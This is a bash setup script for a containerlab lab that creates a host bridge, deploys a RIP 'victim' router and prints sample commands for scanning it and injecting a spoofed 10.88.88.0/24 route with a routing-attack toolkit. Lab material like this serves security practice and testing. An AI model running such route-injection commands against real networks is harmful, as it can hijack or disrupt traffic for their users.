#!/usr/bin/env bash
# Create the host bridge for the segment, put the host on it, deploy the lab.
set -euo pipefail
BRIDGE=clabrip
HOST_IP=10.40.40.254/24
cd "$(dirname "$0")"
if ! ip link show "$BRIDGE" >/dev/null 2>&1; then sudo ip link add "$BRIDGE" type bridge; fi
sudo ip link set "$BRIDGE" up
sudo ip addr replace "$HOST_IP" dev "$BRIDGE"
sudo containerlab deploy -t rip.clab.yml
cat <<MSG

Lab up. Victim speaks rip on 10.40.40.1. Attack from the host (routopsy-toolkit/):
  sudo .venv/bin/python main.py --interface clabrip --protocol rip --scan --scan-timeout 20
  sudo .venv/bin/python main.py --interface clabrip --protocol rip --inject 10.88.88.0/24 --target 10.40.40.1
Tear down: ./destroy.sh
MSG
